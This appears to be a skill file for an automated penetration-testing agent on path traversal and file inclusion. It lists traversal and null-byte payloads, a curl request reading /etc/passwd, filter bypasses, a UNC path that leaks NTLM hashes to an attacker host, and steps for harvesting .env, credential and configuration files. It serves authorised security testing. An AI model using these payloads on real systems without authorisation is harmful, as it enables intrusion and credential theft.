# Path Traversal / File Inclusion (WSTG-ATHZ-01)

Objective: find input vectors used in file operations, then break out of the intended directory to read/include arbitrary files.

**Enumerate candidate vectors** first: params with file-like names/values
(`?item=ikki.html`, `?file=content`, `?home=index.htm`), unusual file
extensions, and cookies that drive template/page selection
(`Cookie: ...TEMPLATE=flower`).

```bash
# Classic traversal — needs correct depth and OS knowledge (don't request
# /etc/passwd from an IIS box)
curl -s "https://<TARGET>/getUserProfile.jsp?item=../../../../etc/passwd"
```

**Scope note**: LFI→RCE via PHP wrappers (`php://filter`, `zip://`, `data://`) and RFI mechanics (the `allow_url_include` gate): `skill_ref('web-injection-other', 'file-command-injection')`.

Path separator/root differs by OS: Unix `/`, Windows `\` or `/` with a drive-letter root, classic Mac `:`. If the first payload fails, change encoding: double-encoding, Unicode variants, null-byte.

- `../` stripped or refused: give the absolute path (`/etc/passwd`, `C:\Windows\win.ini`). It works where the value is used alone or joined by a function that an absolute path resets (Python `os.path.join`, .NET `Path.Combine`), not behind a concatenated folder.
- The value must start with the application's folder: keep it and climb from there (`/var/www/images/../../../etc/passwd`).
- A required extension: `../../../etc/passwd%00.png` (the check sees `.png`, the file call stops at the NUL). PHP before 5.3.4 and Java before 7u40; later ones refuse the path.

**Windows-specific quirks**: shell commands silently ignore trailing `<`/`>`, unmatched quotes, and extra `./`/`../nonexistent/../` segments appended to a valid filename — useful for defeating naive extension-suffix blocklists. Windows API calls strip trailing periods and spaces from filenames outright. **UNC paths** (`\\attacker_ip\share\file`) can make the app reach out over SMB — if it does, the Windows box may leak its machine account's NTLM hash to your listener (capturable/crackable), and UNC can also reach files on shares the app has access to but you don't directly. **NT device namespace** paths (`\\.\GLOBALROOT\Device\HarddiskVolume1\`, `\\.\CdRom0\`) can reference raw volumes bypassing normal drive-letter ACLs.

**Gray-box**: grep the source for inclusion sinks directly —
```
PHP:      include(), include_once(), require(), require_once(), fopen(), readfile()
JSP:      java.io.File(), java.io.FileReader()
ASP:      include file, include virtual
```
For PHP specifically: `(include|require)(_once)?\s*['"(]?\s*\$_(GET|POST|COOKIE)` flags direct user-input-to-inclusion flows fast. Also check "sanitizing" functions that strip `../` — naive single-pass replacement is bypassed by overlapping sequences:
```php
// filename = Request.QueryString("file"); Replace(filename, "/","\"); Replace(filename, "..\","");
```
```
file=....//....//boot.ini
file=....\\....\\boot.ini
```
(the inner `..` survives the single-pass replace, and the leftover dots/slashes reassemble a valid traversal).

**From a read to what it opens.** `/etc/passwd` proves the read; the application's own files are what it is worth. Follow the names, one request at a time, each file telling the next:

1. The process: `/proc/self/cmdline` names the start file, `/proc/self/environ` the settings, `/proc/self/cwd/<file>` reaches the application's directory where links are followed. On Windows, `web.config` of the site's root.
2. The start file and the configuration: `.env`, the framework's settings, `package.json`, `requirements.txt`, `WEB-INF/web.xml`, and the host names, routes and modules they name.
3. The files those name: route tables, the code of the routes that take input or check a role. Not the whole application.

Where nothing names a file, another answer for a directory that exists than for one that does not gives the directories. Keep each file as it came under `loot/`; a credential in one is recorded by reference (`record_cred`), its value nowhere else. Then read them as code (`skill_load('code-audit-methodology')`): a route no page links, a check one route lacks, a query built from input, a key written in the code. Each is a lead with the file and line as what was seen, proved on the live target. The rules of engagement bound what is read: name in the hand-back what was left.

**Write primitive to execution without direct web reachability**: a traversal or upload that writes a file outside the intended directory is only half the chain. Characterise the write first: create, overwrite or append; which directory, filename, extension and byte contents you control; encoding conversions; whether symlinks follow; what triggers processing. Then inventory internal resolvers that would consume the written file — view/template search paths, autoloaders and include paths, plugin/extension directories, bootstrap/config files, job/queue hooks, compiled-template and cache directories. Test with a harmless marker file and the normal application route (not by requesting the written file directly); an HTTP extension allowlist does not block inclusion from an internal resolver. The IIS webroot chain in `skill_ref('web-business-logic', 'file-upload')` is one instance; PHP file-source escalation is in `skill_ref('web-injection-other', 'php-lfi-chains')`.

Tools: DotDotPwn, wfuzz traversal wordlist, ZAP/Burp, feroxbuster.
